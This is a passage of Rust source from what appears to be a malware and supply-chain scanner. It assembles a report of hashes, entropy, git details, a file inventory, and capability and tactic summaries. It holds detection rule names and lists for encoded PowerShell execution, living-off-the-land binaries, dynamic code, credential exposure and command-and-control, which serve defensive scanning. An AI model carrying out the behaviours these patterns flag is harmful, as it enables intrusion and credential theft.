use crate::analysis::deps::Dependency;
use crate::analysis::file_type::FileType;
use crate::risk::{self, BucketScore};
use crate::types::{Finding, Severity, Verdict};
use md5::Md5;
use regex::Regex;
use serde::Serialize;
use sha1::Sha1;
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, BTreeSet};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::OnceLock;

/// Everything an analyst needs to understand a scan without re-aggregating
/// the raw findings array. This is additive to the existing JSON schema; all
/// legacy top-level keys (`verdict`, `risk_score`, `findings`, ...) are kept.
#[derive(Debug, Serialize)]
pub struct Overview {
    pub summary: String,
    pub target: TargetInfo,
    pub scan: ScanInfo,
    pub risk: RiskOverview,
    pub findings: FindingsOverview,
    pub capabilities: Vec<CapabilitySummary>,
    pub tactics: Vec<TacticSummary>,
    pub indicators: Indicators,
    pub inventory: InventoryOverview,
    pub dependencies: DependencyOverview,
    pub coverage: CoverageInfo,
    pub affected_files: Vec<AffectedFile>,
    pub priority_findings: Vec<Finding>,
    pub verdict_reasons: Vec<String>,
    pub next_steps: Vec<String>,
}

#[derive(Debug, Serialize)]
pub struct TargetInfo {
    pub path: String,
    pub name: String,
    pub kind: String,
    pub size_bytes: u64,
    pub files_scanned: usize,
    pub file_types: BTreeMap<String, usize>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub file: Option<TargetFile>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub git: Option<GitInfo>,
}

#[derive(Debug, Serialize)]
pub struct TargetFile {
    pub path: String,
    pub file_type: String,
    pub extension: Option<String>,
    pub size_bytes: u64,
    pub sha256: Option<String>,
    pub sha1: Option<String>,
    pub md5: Option<String>,
    pub entropy: Option<f64>,
    pub lines: Option<usize>,
    pub executable: bool,
    pub hidden: bool,
}

#[derive(Debug, Serialize)]
pub struct GitInfo {
    pub repository_root: String,
    pub branch: Option<String>,
    pub head_commit: Option<String>,
    pub remote_url: Option<String>,
}

#[derive(Debug, Serialize)]
pub struct ScanInfo {
    pub tool_version: &'static str,
    pub duration_ms: u64,
    pub deep: bool,
    pub sandbox: bool,
    pub offline: bool,
    pub intel: bool,
    pub min_severity: String,
    pub max_size_mb: u64,
    pub displayed_findings: usize,
    pub suppressed_findings: usize,
}

#[derive(Debug, Serialize)]
pub struct RiskOverview {
    pub verdict: String,
    pub score: u8,
    pub deduplicated_signals: usize,
    /// Findings excluded from the displayed analysis by `--min-severity`.
    /// They still contributed to the verdict and score.
    pub hidden_findings: usize,
    pub blocking_findings: Vec<Finding>,
    pub buckets: Vec<BucketScore>,
}

#[derive(Debug, Serialize)]
pub struct FindingsOverview {
    pub total: usize,
    pub highest_severity: Option<String>,
    /// Always contains all five severity keys (zero when absent).
    pub by_severity: BTreeMap<String, usize>,
    pub by_category: BTreeMap<String, usize>,
    pub top_rules: Vec<RuleCount>,
}

#[derive(Debug, Serialize)]
pub struct RuleCount {
    pub rule: String,
    pub count: usize,
    pub highest_severity: String,
    pub category: String,
}

#[derive(Debug, Serialize)]
pub struct CapabilitySummary {
    pub id: &'static str,
    pub label: &'static str,
    pub description: &'static str,
    pub present: bool,
    pub findings: usize,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub highest_severity: Option<String>,
    pub rules: Vec<String>,
}

#[derive(Debug, Serialize)]
pub struct TechniqueRef {
    pub id: String,
    pub name: String,
}

#[derive(Debug, Serialize)]
pub struct TacticSummary {
    pub id: &'static str,
    pub name: &'static str,
    pub findings: usize,
    pub highest_severity: String,
    pub rules: Vec<String>,
    pub techniques: Vec<TechniqueRef>,
}

#[derive(Debug, Serialize)]
pub struct Indicators {
    pub urls: Vec<String>,
    pub domains: Vec<String>,
    pub ip_addresses: Vec<String>,
    pub emails: Vec<String>,
    pub file_hashes: Vec<String>,
    pub suspicious_commands: Vec<String>,
}

#[derive(Debug, Serialize)]
pub struct LanguageCount {
    pub language: String,
    pub files: usize,
    pub bytes: u64,
}

#[derive(Debug, Serialize)]
pub struct FileSummary {
    pub path: String,
    pub category: String,
    pub size_bytes: u64,
}

#[derive(Debug, Serialize)]
pub struct NotableFile {
    pub path: String,
    pub file_type: String,
    pub size_bytes: u64,
    pub reason: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub sha256: Option<String>,
}

#[derive(Debug, Serialize)]
pub struct InventoryOverview {
    pub total_files: usize,
    pub total_bytes: u64,
    pub categories: BTreeMap<String, usize>,
    pub languages: Vec<LanguageCount>,
    pub binary_files: usize,
    pub archive_files: usize,
    pub executable_files: usize,
    pub hidden_files: usize,
    pub test_files: usize,
    pub doc_files: usize,
    pub notable_files: Vec<NotableFile>,
    pub largest_files: Vec<FileSummary>,
}

#[derive(Debug, Serialize)]
pub struct DependencyEntry {
    pub ecosystem: String,
    pub name: String,
    pub version: String,
}

#[derive(Debug, Serialize)]
pub struct DependencyOverview {
    pub total: usize,
    pub unique: usize,
    pub by_ecosystem: BTreeMap<String, usize>,
    pub manifests: Vec<String>,
    pub packages: Vec<DependencyEntry>,
    pub risk_findings: usize,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub highest_risk_severity: Option<String>,
}

#[derive(Debug, Serialize)]
pub struct BaselineOverview {
    pub compared: bool,
    pub new: usize,
    pub resolved: usize,
}

#[derive(Debug, Serialize)]
pub struct CoverageInfo {
    pub deep: bool,
    pub sandbox_requested: bool,
    pub sandbox_executed: bool,
    pub offline: bool,
    pub intel: bool,
    pub max_size_mb: u64,
    pub skipped_directories: Vec<&'static str>,
    pub suppressed_findings: usize,
    pub baseline: BaselineOverview,
    pub limitations: Vec<String>,
}

#[derive(Debug, Serialize)]
pub struct AffectedFile {
    pub path: String,
    pub findings: usize,
    pub highest_severity: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub sha256: Option<String>,
}

pub struct ScanFlags<'a> {
    pub deep: bool,
    pub sandbox: bool,
    pub sandbox_executed: bool,
    pub offline: bool,
    pub intel: bool,
    pub max_size_mb: u64,
    pub min_severity: &'a str,
    pub suppressed: usize,
    pub displayed_findings: usize,
    pub has_baseline: bool,
    pub baseline_new: usize,
    pub baseline_resolved: usize,
}

#[allow(clippy::too_many_arguments)]
pub fn build(
    target_path: &Path,
    files: &[PathBuf],
    types: &[FileType],
    dependencies: &[Dependency],
    findings: &[Finding],
    all_findings: &[Finding],
    verdict: Verdict,
    score: u8,
    duration_ms: u64,
    flags: &ScanFlags<'_>,
) -> Overview {
    let hidden_findings = all_findings.len().saturating_sub(findings.len());
    let is_dir = target_path.is_dir();
    let name = target_path
        .file_name()
        .and_then(|n| n.to_str())
        .map(|s| s.to_string())
        .unwrap_or_else(|| target_path.display().to_string());

    let mut file_types: BTreeMap<String, usize> = BTreeMap::new();
    for ft in types {
        *file_types.entry(ft.as_str().to_string()).or_insert(0) += 1;
    }

    let mut total_size = 0u64;
    for file in files {
        if let Ok(meta) = std::fs::metadata(file) {
            total_size += meta.len();
        }
    }

    let target_file = if is_dir {
        None
    } else {
        build_target_file(target_path, types.first().copied())
    };
    let git = git_info(target_path);

    let details = risk::score_details(all_findings);
    let blocking_findings: Vec<Finding> = all_findings
        .iter()
        .filter(|finding| risk::is_blocking(finding))
        .take(10)
        .cloned()
        .collect();

    let findings_overview = summarize_findings(findings);
    let inventory = summarize_inventory(files, types);
    let dependencies_overview = summarize_dependencies(dependencies, files, findings);
    let capabilities = summarize_capabilities(findings);
    let tactics = summarize_tactics(findings);
    let indicators = extract_indicators(findings, target_path, is_dir);
    let affected_files = affected_files(findings);
    let verdict_reasons = explain_verdict(
        verdict,
        score,
        findings,
        hidden_findings,
        &findings_overview,
        &details,
    );
    let summary = build_summary(
        &name,
        is_dir,
        files.len(),
        total_size,
        &inventory,
        verdict,
        score,
        &findings_overview,
        &blocking_findings,
    );
    let next_steps = build_next_steps(verdict, all_findings, flags);
    let coverage = build_coverage(target_path, all_findings, hidden_findings, flags);

    Overview {
        summary,
        target: TargetInfo {
            path: target_path.display().to_string(),
            name,
            kind: if is_dir { "directory" } else { "file" }.to_string(),
            size_bytes: total_size,
            files_scanned: files.len(),
            file_types,
            file: target_file,
            git,
        },
        scan: ScanInfo {
            tool_version: env!("CARGO_PKG_VERSION"),
            duration_ms,
            deep: flags.deep,
            sandbox: flags.sandbox,
            offline: flags.offline,
            intel: flags.intel,
            min_severity: flags.min_severity.to_string(),
            max_size_mb: flags.max_size_mb,
            displayed_findings: flags.displayed_findings,
            suppressed_findings: flags.suppressed,
        },
        risk: RiskOverview {
            verdict: verdict.as_str().to_string(),
            score,
            deduplicated_signals: details.deduplicated_signals,
            hidden_findings,
            blocking_findings,
            buckets: details.buckets,
        },
        findings: findings_overview,
        capabilities,
        tactics,
        indicators,
        inventory,
        dependencies: dependencies_overview,
        coverage,
        affected_files,
        priority_findings: priority_findings(findings),
        verdict_reasons,
        next_steps,
    }
}

fn build_target_file(path: &Path, file_type: Option<FileType>) -> Option<TargetFile> {
    let meta = std::fs::metadata(path).ok()?;
    let extension = path
        .extension()
        .and_then(|e| e.to_str())
        .map(|e| e.to_lowercase());
    let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("");
    let digests = digest_file(path);
    let lines = if meta.len() <= 10 * 1024 * 1024 && is_text_type(file_type) {
        let content = crate::analysis::scan::read_text(path);
        Some(content.lines().count())
    } else {
        None
    };
    Some(TargetFile {
        path: path.display().to_string(),
        file_type: file_type
            .map(|ft| ft.as_str().to_string())
            .unwrap_or_else(|| "unknown".to_string()),
        extension,
        size_bytes: meta.len(),
        sha256: digests.as_ref().map(|d| d.sha256.clone()),
        sha1: digests.as_ref().map(|d| d.sha1.clone()),
        md5: digests.as_ref().map(|d| d.md5.clone()),
        entropy: digests.as_ref().map(|d| d.entropy),
        lines,
        executable: is_executable(path),
        hidden: name.starts_with('.'),
    })
}

struct FileDigests {
    sha256: String,
    sha1: String,
    md5: String,
    entropy: f64,
}

fn digest_file(path: &Path) -> Option<FileDigests> {
    let meta = std::fs::metadata(path).ok()?;
    if meta.len() > 512 * 1024 * 1024 {
        return None;
    }
    let mut file = std::fs::File::open(path).ok()?;
    let mut sha256 = Sha256::new();
    let mut sha1 = Sha1::new();
    let mut md5 = Md5::new();
    let mut counts = [0u64; 256];
    let mut total = 0u64;
    let mut buffer = [0u8; 64 * 1024];
    loop {
        let read = file.read(&mut buffer).ok()?;
        if read == 0 {
            break;
        }
        let chunk = &buffer[..read];
        sha256.update(chunk);
        sha1.update(chunk);
        md5.update(chunk);
        for &byte in chunk {
            counts[byte as usize] += 1;
        }
        total += read as u64;
    }
    let mut entropy = 0.0f64;
    if total > 0 {
        let total_f = total as f64;
        for &count in &counts {
            if count > 0 {
                let p = count as f64 / total_f;
                entropy -= p * p.log2();
            }
        }
    }
    Some(FileDigests {
        sha256: format!("{:x}", sha256.finalize()),
        sha1: format!("{:x}", sha1.finalize()),
        md5: format!("{:x}", md5.finalize()),
        entropy: (entropy * 1000.0).round() / 1000.0,
    })
}

fn sha256_file(path: &Path) -> Option<String> {
    let meta = std::fs::metadata(path).ok()?;
    if meta.len() > 25 * 1024 * 1024 {
        return None;
    }
    let mut file = std::fs::File::open(path).ok()?;
    let mut hasher = Sha256::new();
    let mut buffer = [0u8; 64 * 1024];
    loop {
        let read = file.read(&mut buffer).ok()?;
        if read == 0 {
            break;
        }
        hasher.update(&buffer[..read]);
    }
    Some(format!("{:x}", hasher.finalize()))
}

fn is_text_type(file_type: Option<FileType>) -> bool {
    matches!(
        file_type,
        Some(
            FileType::Source
                | FileType::Script
                | FileType::Text
                | FileType::Config
                | FileType::Unknown
        )
    )
}

fn is_executable(path: &Path) -> bool {
    let meta = match std::fs::metadata(path) {
        Ok(meta) => meta,
        Err(_) => return false,
    };
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        if meta.permissions().mode() & 0o111 != 0 {
            return true;
        }
    }
    #[cfg(not(unix))]
    let _ = meta;
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_lowercase();
    matches!(
        ext.as_str(),
        "exe" | "dll" | "so" | "dylib" | "bat" | "cmd" | "com" | "scr" | "msi" | "ps1" | "sh"
    )
}

fn git_info(target: &Path) -> Option<GitInfo> {
    let start = if target.is_dir() {
        target.to_path_buf()
    } else {
        target.parent()?.to_path_buf()
    };
    let mut current = Some(start.as_path());
    while let Some(dir) = current {
        let dot_git = dir.join(".git");
        if dot_git.exists() {
            let git_dir = if dot_git.is_dir() {
                dot_git
            } else {
                let pointer = std::fs::read_to_string(&dot_git).ok()?;
                let relative = pointer.trim().strip_prefix("gitdir:")?.trim();
                let path = PathBuf::from(relative);
                if path.is_absolute() {
                    path
                } else {
                    dir.join(path)
                }
            };

            let mut branch = None;
            let mut head_commit = None;
            if let Ok(head) = std::fs::read_to_string(git_dir.join("HEAD")) {
                let head = head.trim();
                if let Some(reference) = head.strip_prefix("ref:") {
                    let reference = reference.trim();
                    branch = reference
                        .strip_prefix("refs/heads/")
                        .map(|s| s.to_string());
                    if let Ok(value) = std::fs::read_to_string(git_dir.join(reference)) {
                        head_commit = value.lines().next().map(|l| l.trim().to_string());
                    } else if let Ok(packed) = std::fs::read_to_string(git_dir.join("packed-refs"))
                    {
                        for line in packed.lines() {
                            if line.starts_with('#') || line.starts_with('^') {
                                continue;
                            }
                            let mut parts = line.split_whitespace();
                            if let (Some(hash), Some(name)) = (parts.next(), parts.next()) {
                                if name == reference {
                                    head_commit = Some(hash.to_string());
                                    break;
                                }
                            }
                        }
                    }
                } else if !head.is_empty() {
                    head_commit = Some(head.to_string());
                }
            }

            let remote_url = read_origin_remote(&git_dir);
            return Some(GitInfo {
                repository_root: dir.display().to_string(),
                branch,
                head_commit,
                remote_url,
            });
        }
        current = dir.parent();
    }
    None
}

fn read_origin_remote(git_dir: &Path) -> Option<String> {
    let config = std::fs::read_to_string(git_dir.join("config")).ok()?;
    let mut in_origin = false;
    for line in config.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with('[') {
            in_origin = trimmed == "[remote \"origin\"]";
            continue;
        }
        if in_origin {
            if let Some((key, value)) = trimmed.split_once('=') {
                if key.trim() == "url" {
                    return Some(sanitize_url_credentials(value.trim()));
                }
            }
        }
    }
    None
}

fn sanitize_url_credentials(url: &str) -> String {
    let Some(scheme_end) = url.find("://") else {
        return url.to_string();
    };
    let rest_start = scheme_end + 3;
    if let Some(at) = url[rest_start..].find('@') {
        let at = rest_start + at;
        format!("{}***@{}", &url[..rest_start], &url[at + 1..])
    } else {
        url.to_string()
    }
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Category {
    Source,
    Config,
    Test,
    Docs,
    Binary,
    Archive,
    Document,
    Other,
}

impl Category {
    fn key(self) -> &'static str {
        match self {
            Category::Source => "source",
            Category::Config => "config",
            Category::Test => "tests",
            Category::Docs => "docs",
            Category::Binary => "binary",
            Category::Archive => "archive",
            Category::Document => "document",
            Category::Other => "other",
        }
    }
}

fn classify_path(path: &Path, file_type: FileType) -> Category {
    let lower = path.to_string_lossy().replace('\\', "/").to_lowercase();
    let name = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("")
        .to_lowercase();
    match file_type {
        FileType::BinaryElf
        | FileType::BinaryPe
        | FileType::BinaryMachO
        | FileType::Bytecode
        | FileType::Package => return Category::Binary,
        FileType::Archive => return Category::Archive,
        FileType::Document => {
            if lower.ends_with(".md") || lower.ends_with(".rst") || lower.ends_with(".adoc") {
                return Category::Docs;
            }
            return Category::Document;
        }
        FileType::WindowsArtifact | FileType::Database => return Category::Other,
        _ => {}
    }
    if is_test_path(&lower, &name) {
        return Category::Test;
    }
    if is_docs_path(&lower, &name) {
        return Category::Docs;
    }
    if file_type == FileType::Config || is_config_name(&name, path) {
        return Category::Config;
    }
    match file_type {
        FileType::Source | FileType::Script => Category::Source,
        _ => Category::Other,
    }
}

fn is_test_path(lower: &str, name: &str) -> bool {
    const DIRS: &[&str] = &[
        "/tests/",
        "/test/",
        "/spec/",
        "/specs/",
        "/__tests__/",
        "/__test__/",
        "/mocks/",
        "/__mocks__/",
        "/benchmarks/",
        "/benchmark/",
        "/fixtures/",
    ];
    DIRS.iter().any(|dir| lower.contains(dir))
        || lower.starts_with("tests/")
        || lower.starts_with("test/")
        || lower.starts_with("spec/")
        || name.starts_with("test_")
        || name.ends_with("_test.rs")
        || name.ends_with("_test.py")
        || name.ends_with("_test.go")
        || name.starts_with("conftest")
        || name.contains(".test.")
        || name.contains(".spec.")
}

fn is_docs_path(lower: &str, name: &str) -> bool {
    const DIRS: &[&str] = &[
        "/docs/",
        "/doc/",
        "/documentation/",
        "/examples/",
        "/example/",
        "/samples/",
        "/sample/",
    ];
    DIRS.iter().any(|dir| lower.contains(dir))
        || lower.starts_with("docs/")
        || lower.starts_with("doc/")
        || lower.starts_with("examples/")
        || lower.starts_with("samples/")
        || lower.ends_with(".md")
        || lower.ends_with(".rst")
        || lower.ends_with(".adoc")
        || name.starts_with("readme")
        || name.starts_with("changelog")
        || name.starts_with("contributing")
}

fn is_config_name(name: &str, path: &Path) -> bool {
    if matches!(
        name,
        "dockerfile"
            | "makefile"
            | "cmakelists.txt"
            | "package.json"
            | "package-lock.json"
            | "cargo.toml"
            | "cargo.lock"
            | "pyproject.toml"
            | "requirements.txt"
            | "go.mod"
            | "go.sum"
            | "pom.xml"
            | "build.gradle"
            | ".env"
            | ".gitignore"
            | ".dockerignore"
    ) || name.starts_with("dockerfile.")
    {
        return true;
    }
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_lowercase();
    matches!(
        ext.as_str(),
        "yml" | "yaml"
            | "toml"
            | "json"
            | "json5"
            | "ini"
            | "cfg"
            | "conf"
            | "properties"
            | "xml"
            | "tf"
            | "tfvars"
            | "hcl"
            | "lock"
            | "gradle"
            | "cmake"
            | "mk"
    )
}

fn language_for_ext(ext: &str) -> Option<&'static str> {
    match ext {
        "js" | "mjs" | "cjs" => Some("JavaScript"),
        "jsx" => Some("JavaScript (JSX)"),
        "ts" => Some("TypeScript"),
        "tsx" => Some("TypeScript (TSX)"),
        "py" | "pyw" => Some("Python"),
        "rs" => Some("Rust"),
        "go" => Some("Go"),
        "java" => Some("Java"),
        "kt" | "kts" => Some("Kotlin"),
        "scala" => Some("Scala"),
        "c" | "h" => Some("C"),
        "cc" | "cpp" | "cxx" | "hpp" | "hh" => Some("C++"),
        "cs" => Some("C#"),
        "rb" => Some("Ruby"),
        "php" => Some("PHP"),
        "swift" => Some("Swift"),
        "m" | "mm" => Some("Objective-C"),
        "sh" | "bash" | "zsh" | "fish" => Some("Shell"),
        "ps1" | "psm1" | "psd1" => Some("PowerShell"),
        "bat" | "cmd" => Some("Batch"),
        "lua" => Some("Lua"),
        "dart" => Some("Dart"),
        "ex" | "exs" => Some("Elixir"),
        "erl" | "hrl" => Some("Erlang"),
        "hs" => Some("Haskell"),
        "pl" | "pm" => Some("Perl"),
        "r" => Some("R"),
        "sql" => Some("SQL"),
        "html" | "htm" => Some("HTML"),
        "css" | "scss" | "sass" | "less" => Some("CSS"),
        "vue" => Some("Vue"),
        "svelte" => Some("Svelte"),
        "sol" => Some("Solidity"),
        "zig" => Some("Zig"),
        "nim" => Some("Nim"),
        "groovy" => Some("Groovy"),
        "vbs" | "vba" => Some("VBScript"),
        "asm" | "s" => Some("Assembly"),
        _ => None,
    }
}

fn summarize_inventory(files: &[PathBuf], types: &[FileType]) -> InventoryOverview {
    let mut categories: BTreeMap<String, usize> = BTreeMap::new();
    let mut languages: BTreeMap<&'static str, (usize, u64)> = BTreeMap::new();
    let mut total_bytes = 0u64;
    let mut binary_files = 0usize;
    let mut archive_files = 0usize;
    let mut executable_files = 0usize;
    let mut hidden_files = 0usize;
    let mut test_files = 0usize;
    let mut doc_files = 0usize;
    let mut notable_raw: Vec<(u8, u64, PathBuf, String, String)> = Vec::new();
    let mut file_summaries: Vec<FileSummary> = Vec::new();

    for (index, file) in files.iter().enumerate() {
        let file_type = types.get(index).copied().unwrap_or(FileType::Unknown);
        let size = std::fs::metadata(file).map(|m| m.len()).unwrap_or(0);
        total_bytes += size;
        let category = classify_path(file, file_type);
        *categories.entry(category.key().to_string()).or_insert(0) += 1;
        if matches!(category, Category::Binary | Category::Archive) {
            binary_files += 1;
        }
        if category == Category::Archive {
            archive_files += 1;
        }
        if category == Category::Test {
            test_files += 1;
        }
        if category == Category::Docs {
            doc_files += 1;
        }
        let name = file.file_name().and_then(|n| n.to_str()).unwrap_or("");
        if name.starts_with('.') {
            hidden_files += 1;
        }
        if is_executable(file) {
            executable_files += 1;
        }
        if matches!(
            category,
            Category::Source | Category::Test | Category::Docs
        ) {
            if let Some(ext) = file
                .extension()
                .and_then(|e| e.to_str())
                .map(|e| e.to_lowercase())
            {
                if let Some(language) = language_for_ext(&ext) {
                    let entry = languages.entry(language).or_insert((0, 0));
                    entry.0 += 1;
                    entry.1 += size;
                }
            }
        }
        file_summaries.push(FileSummary {
            path: file.display().to_string(),
            category: category.key().to_string(),
            size_bytes: size,
        });

        if let Some((priority, reason)) = notable_reason(file_type, category, file) {
            notable_raw.push((
                priority,
                size,
                file.clone(),
                file_type.as_str().to_string(),
                reason,
            ));
        }
    }

    file_summaries.sort_by(|a, b| {
        b.size_bytes
            .cmp(&a.size_bytes)
            .then_with(|| a.path.cmp(&b.path))
    });
    file_summaries.truncate(8);

    notable_raw.sort_by(|a, b| {
        b.0.cmp(&a.0)
            .then_with(|| b.1.cmp(&a.1))
            .then_with(|| a.2.cmp(&b.2))
    });
    notable_raw.truncate(40);
    let notable_files = notable_raw
        .into_iter()
        .map(|(_, size, path, file_type, reason)| NotableFile {
            sha256: sha256_file(&path),
            path: path.display().to_string(),
            file_type,
            size_bytes: size,
            reason,
        })
        .collect();

    let mut language_list: Vec<LanguageCount> = languages
        .into_iter()
        .map(|(language, (files, bytes))| LanguageCount {
            language: language.to_string(),
            files,
            bytes,
        })
        .collect();
    language_list.sort_by(|a, b| b.bytes.cmp(&a.bytes).then_with(|| a.language.cmp(&b.language)));

    InventoryOverview {
        total_files: files.len(),
        total_bytes,
        categories,
        languages: language_list,
        binary_files,
        archive_files,
        executable_files,
        hidden_files,
        test_files,
        doc_files,
        notable_files,
        largest_files: file_summaries,
    }
}

fn notable_reason(file_type: FileType, category: Category, path: &Path) -> Option<(u8, String)> {
    let reason = match file_type {
        FileType::BinaryPe => Some((5, "PE executable or DLL")),
        FileType::BinaryElf => Some((5, "ELF executable or shared object")),
        FileType::BinaryMachO => Some((5, "Mach-O executable or dylib")),
        FileType::Bytecode => Some((4, "bytecode / JVM / WebAssembly container")),
        FileType::WindowsArtifact => Some((
            4,
            "Windows artifact (shortcut, registry, installer, task)",
        )),
        FileType::Archive => Some((3, "archive container (may hold embedded payloads)")),
        FileType::Package => Some((3, "OS package")),
        FileType::Database => Some((2, "database file")),
        FileType::Script => Some((1, "script file")),
        _ => None,
    };
    if let Some((priority, text)) = reason {
        return Some((priority, text.to_string()));
    }
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_lowercase();
    if matches!(
        ext.as_str(),
        "exe" | "dll"
            | "so"
            | "dylib"
            | "bat"
            | "cmd"
            | "ps1"
            | "vbs"
            | "scr"
            | "msi"
            | "lnk"
            | "reg"
    ) {
        return Some((3, format!("executable/script artifact (.{ext})")));
    }
    if category == Category::Document {
        return Some((
            1,
            "document (may contain macros or embedded objects)".to_string(),
        ));
    }
    None
}

const CAPABILITIES: &[(&str, &str, &str)] = &[
    (
        "process-execution",
        "Process execution",
        "Can launch shells, subprocesses, or other executables.",
    ),
    (
        "dynamic-code",
        "Dynamic code",
        "Evaluates, compiles, or decodes code at runtime.",
    ),
    (
        "network",
        "Network access",
        "Can fetch remote content or communicate over sockets.",
    ),
    (
        "filesystem",
        "Filesystem changes",
        "Can modify permissions, delete files, or follow links outside the tree.",
    ),
    (
        "credential-exposure",
        "Credential exposure",
        "Hardcoded secrets, tokens, keys, or password material were detected.",
    ),
    (
        "obfuscation",
        "Obfuscation / encoding",
        "Uses encodings, escape sequences, packed payloads, or hidden execution.",
    ),
    (
        "persistence",
        "Persistence",
        "Install hooks, registry writes, scheduled tasks, or autostart behavior.",
    ),
    (
        "privilege",
        "Privileged execution",
        "Requests root/privileged containers or host-level capabilities.",
    ),
    (
        "supply-chain",
        "Supply chain",
        "Dependencies, lockfiles, build scripts, or CI configuration carry risk.",
    ),
    (
        "injection",
        "Injection sinks",
        "User-controlled data reaches eval, shell, SQL, template, or deserialization sinks.",
    ),
    (
        "archive-document",
        "Archive / document payloads",
        "Archive, document, polyglot, or Windows container findings were reported.",
    ),
];

fn capability_ids(rule: &str) -> Vec<&'static str> {
    let r = rule.to_ascii_lowercase();
    let mut ids = Vec::new();
    let mut add = |id: &'static str| {
        if !ids.contains(&id) {
            ids.push(id);
        }
    };

    if r == "dangerous.child-process"
        || r == "dangerous.exec-call"
        || r == "dangerous.spawn-call"
        || r == "dangerous.system-call"
        || r == "dangerous.os-system"
        || r == "dangerous.subprocess"
        || r == "dangerous.runtime-exec"
        || r == "dangerous.process-builder"
        || r == "ast.js-process-call"
        || r == "ast.py-process-call"
        || r == "android.runtime-exec"
        || r == "android.process-builder"
        || r.starts_with("dangerous.lolbin")
        || r.contains("powershell")
        || r == "build.makefile-shell"
        || r.starts_with("config.ci-shell-command")
    {
        add("process-execution");
    }
    if r == "dangerous.exec-eval"
        || r == "ast.js-dangerous-call"
        || r == "ast.py-dangerous-call"
        || r.ends_with("-tainted-sink")
        || r == "obfuscation.eval-base64"
        || r == "obfuscation.python-exec-decode"
        || r == "obfuscation.python-compile"
        || r == "obfuscation.powershell-iex-b64"
        || r == "dangerous.powershell-iex"
        || r == "dangerous.powershell-encoded"
        || (r.starts_with("ast.") && r.contains("dangerous-call"))
    {
        add("dynamic-code");
    }
    if r.starts_with("dangerous.network-")
        || r.contains("socket")
        || r.contains("download")
        || r.starts_with("intel.")
        || r.contains("url-match")
    {
        add("network");
    }
    if r.starts_with("dangerous.fs-")
        || r.contains("rmtree")
        || r.contains("chmod")
        || r.starts_with("symlink.")
        || r == "archive.path-traversal"
        || r == "archive.symlink-escape"
    {
        add("filesystem");
    }
    if r.starts_with("secrets.")
        || r.contains("secret")
        || r.contains("private-key")
        || r.contains("credential")
        || r.contains("api-key")
        || r.contains("token")
    {
        add("credential-exposure");
    }
    if r.starts_with("obfuscation.")
        || r.contains("base64")
        || r.starts_with("polyglot.")
        || r.starts_with("windows.lnk")
        || r.contains("encoded")
        || r == "dangerous.powershell-hidden"
    {
        add("obfuscation");
    }
    if r == "build.npm-script"
        || r == "build.setuppy-exec"
        || r.starts_with("windows.reg-persistence")
        || r.starts_with("windows.task")
        || r.contains("persistence")
        || r.contains("startup")
    {
        add("persistence");
    }
    if r.contains("privileged")
        || r.contains("dockerfile-root")
        || r.contains("docker-socket")
        || r.starts_with("config.kubernetes")
        || r.starts_with("config.docker")
    {
        add("privilege");
    }
    if r.starts_with("deps.")
        || r.starts_with("build.")
        || r.starts_with("config.ci-")
        || r.contains("unpinned")
        || r.contains("remote-include")
    {
        add("supply-chain");
    }
    if r.ends_with("-tainted-sink")
        || r.contains("injection")
        || r.contains("deserial")
        || r.contains("template")
        || r.contains("sql")
        || r == "dangerous.exec-eval"
        || r == "ast.js-dangerous-call"
        || r == "ast.py-dangerous-call"
    {
        add("injection");
    }
    if r.starts_with("archive.")
        || r.starts_with("document.")
        || r.starts_with("polyglot.")
        || r.starts_with("windows.")
    {
        add("archive-document");
    }
    ids
}

struct CapabilityAccum {
    findings: usize,
    highest: Option<Severity>,
    rules: BTreeSet<String>,
}

fn summarize_capabilities(findings: &[Finding]) -> Vec<CapabilitySummary> {
    let mut accum: BTreeMap<&'static str, CapabilityAccum> = BTreeMap::new();
    for finding in findings {
        for id in capability_ids(&finding.rule) {
            let entry = accum.entry(id).or_insert_with(|| CapabilityAccum {
                findings: 0,
                highest: None,
                rules: BTreeSet::new(),
            });
            entry.findings += 1;
            if entry
                .highest
                .map(|h| finding.severity > h)
                .unwrap_or(true)
            {
                entry.highest = Some(finding.severity);
            }
            entry.rules.insert(finding.rule.clone());
        }
    }
    CAPABILITIES
        .iter()
        .map(|(id, label, description)| {
            let data = accum.get(id);
            CapabilitySummary {
                id,
                label,
                description,
                present: data.map(|d| d.findings > 0).unwrap_or(false),
                findings: data.map(|d| d.findings).unwrap_or(0),
                highest_severity: data
                    .and_then(|d| d.highest)
                    .map(|s| s.as_str().to_string()),
                rules: data
                    .map(|d| d.rules.iter().take(12).cloned().collect())
                    .unwrap_or_default(),
            }
        })
        .collect()
}

const TACTIC_NAMES: &[(&str, &str)] = &[
    ("execution", "Execution"),
    ("persistence", "Persistence"),
    ("privilege-escalation", "Privilege Escalation"),
    ("defense-evasion", "Defense Evasion"),
    ("credential-access", "Credential Access"),
    ("command-and-control", "Command and Control"),
    ("impact", "Impact"),
    ("supply-chain", "Supply Chain Compromise"),
    ("user-execution", "User Execution"),
    ("custom-detection", "Custom / External Detection"),
];

fn tactic_name(id: &str) -> &'static str {
    TACTIC_NAMES
        .iter()
        .find(|(key, _)| *key == id)
        .map(|(_, name)| *name)
        .unwrap_or("Other")
}

fn tactics_for_rule(rule: &str) -> Vec<(&'static str, &'static str, &'static str)> {
    let r = rule.to_ascii_lowercase();
    let mut out: Vec<(&'static str, &'static str, &'static str)> = Vec::new();
    let mut add = |tactic: &'static str, id: &'static str, name: &'static str| {
        if !out.iter().any(|(t, i, _)| *t == tactic && *i == id) {
            out.push((tactic, id, name));
        }
    };

    let process = r == "dangerous.child-process"
        || r == "dangerous.exec-call"
        || r == "dangerous.spawn-call"
        || r == "dangerous.system-call"
        || r == "dangerous.os-system"
        || r == "dangerous.subprocess"
